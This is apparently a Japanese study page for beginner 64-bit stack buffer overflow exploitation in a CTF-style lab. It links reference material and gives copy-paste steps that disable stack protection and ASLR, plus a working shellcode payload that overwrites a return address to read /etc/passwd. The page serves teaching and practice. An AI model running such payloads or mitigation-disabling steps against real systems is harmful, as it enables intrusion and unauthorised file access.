
# 初級
[The purpose of this paper is to learn the basics of 64 bits buffer overflow.](https://dl.packetstormsecurity.net/papers/attack/64bit-overflow.pdf)

<details><summary>【準備】 gdb-pedaのインストール</summary><div>

gdbの拡張モジュール。  
色がついたり、便利なコマンドが追加されます。  

[longld/peda: PEDA - Python Exploit Development Assistance for GDB](https://github.com/longld/peda)

---
インストール方法

```Shell
git clone https://github.com/longld/peda.git ~/peda
echo "source ~/peda/peda.py" >> ~/.gdbinit
```
---
確認方法

1. gdbを起動
1. プロンプトがgdb-peda$で有る事を確認。

</div></details>

<details><summary>【準備】 gdb-pedaのコマンド</summary><div>  

[gdb-peda 使い方 コマンド一覧 - miyagawNote](http://ta1se1.hatenablog.com/entry/gdb/peda/command)  

|      入力     |                        機能                       |
|:-------------:|:-------------------------------------------------:|
| start [引数]<br>(例:start hogehoge)  | デバッグ開始。main関数でブレーク。<br>(例:hogehogeを引数に与えてデバッグ開始)                  |
| ni            | ステップオーバー実行 (call先の関数内には入らない) |
| b [*アドレス]<br>(例:b *main+6) | 指定したアドレスにブレークポイントを設定。<br>(例:mainから6byte後にブレークポイントを設定)          |
|               |                                                   |
|               |                                                   |
|               |                                                   |
|               |                                                   |
| quit          | 終了                                              |

</div></details>




<details><summary>【準備】 演習に使用するファイルを取得</summary><div>

```Shell
git clone https://github.com/sbtCtf/study.git
```
</div></details>

</div></details>

<details><summary>【手順】 コピペ用</summary><div>

```
gcc -m64 bof.c -o bof -z execstack -fno-stack-protector

sudo sysctl -w kernel.randomize_va_space=0

run $(python -c 'print("A" * 300)')
run $(python -c 'print("A" * 264 + "\x7f\xff\xff\xff\xdc\x90"[::-1])')
run $(python -c 'print("A" * 264)')
x/20xg $rsp
0x7fffffffe190: 0x00007fffffffe388      0x00000002ffffe2e0

7f ff ff ff e3 88

./bof $(python -c 'print( "\xeb\x3f\x5f\x80\x77\x0b\x41\x48\x31\xc0\x04\x02\x48\x31\xf6\x0f\x05\x66\x81\xec\xff\x0f\x48\x8d\x34\x24\x48\x89\xc7\x48\x31\xd2\x66\xba\xff\x0f\x48\x31\xc0\x0f\x05\x48\x31\xff\x40\x80\xc7\x01\x48\x89\xc2\x48\x31\xc0\x04\x01\x0f\x05\x48\x31\xc0\x04\x3c\x0f\x05\xe8\xbc\xff\xff\xff\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64\x41" + "A" * 182 + "\x7f\xff\xff\xff\xe3\xd0"[::-1] )')

```
</div></details>


# 中級
[namdicul's blog 2018 SECCON CTFで出題された「classic pwn」のwriteup](http://tomonori4565.hatenablog.com/entry/2018/11/12/152738)


[ももいろテクノロジー x64でスタックバッファオーバーフローをやってみる](http://inaz2.hatenablog.com/entry/2014/07/04/001851)

# その他
## 参考資料

### スタックのイメージ
[CTFで学ぶ脆弱性（スタックバッファオーバーフロー編・その1） | NTTデータ先端技術株式会社](http://www.intellilink.co.jp/article/column/ctf01.html)

[ASLRがあっても出来るreturn-to-libc攻撃 | 月と燃素と、ひと匙の砂糖](https://7io.org/2010/07/04/17:30:00/)

### GDB使い方
[GDB マニュアル](http://www.asahi-net.or.jp/~wg5k-ickw/html/online/gdb-4.18/gdb_toc.html)

[gdbの使い方のメモ - ももいろテクノロジー](http://inaz2.hatenablog.com/entry/2014/05/03/044943)

[Linux Interactive Exploit Development
with GDB and PEDA](http://ropshell.com/peda/Linux_Interactive_Exploit_Development_with_GDB_and_PEDA_Slides.pdf)

[簡単なプログラムをgdb-pedaで解析する - Szarny.io](http://szarny.hatenablog.com/entry/2017/08/27/174011)

[gdb-peda 使い方 コマンド一覧 - miyagawNote](http://ta1se1.hatenablog.com/entry/gdb/peda/command)

[バッファオーバーフローを実験する(deadbeefとeip奪取) - Szarny.io](http://szarny.hatenablog.com/entry/2017/08/29/050246)

### radare2

[Radare2 はじめの一歩 - trident-shield’s blog](https://trident-shield.hatenablog.com/entry/2018/10/21/010130)

### x64アセンブリ
[x64 アセンブリ 入門 - ゾンビ狩りクラブ](http://www.zombie-hunting-club.com/entry/2017/10/22/010630#leave)

### 様々な攻撃手法
[Return-Oriented Programmingで64ビットLinuxを攻撃する手法 | POSTD](https://postd.cc/64-bit-linux-return-oriented-programming/)  
[CTF Pwn - A painter and a black cat](https://raintrees.net/projects/a-painter-and-a-black-cat/wiki/CTF_Pwn)

[pwnに関する初歩的ないくつかの手順を確認する - moragramming!](https://moraprogramming.hateblo.jp/entry/2017/12/25/231943)

### scapy

[Scapyで作る・解析するパケット](https://www.slideshare.net/takahoyo/scapy-53353876)
[secdev/scapy: Scapy: the Python-based interactive packet manipulation program & library. Supports Python 2 & Python 3.](https://github.com/secdev/scapy)
[scapy – Pythonベースのインタラクティブなパケット操作 – GitHubじゃ！Pythonじゃ！](https://githubja.com/secdev/scapy)

### 問題集

[ROP Emporium Writeup(32bit) - yyy](http://ywkw1717.hatenablog.com/entry/2017/12/07/235405)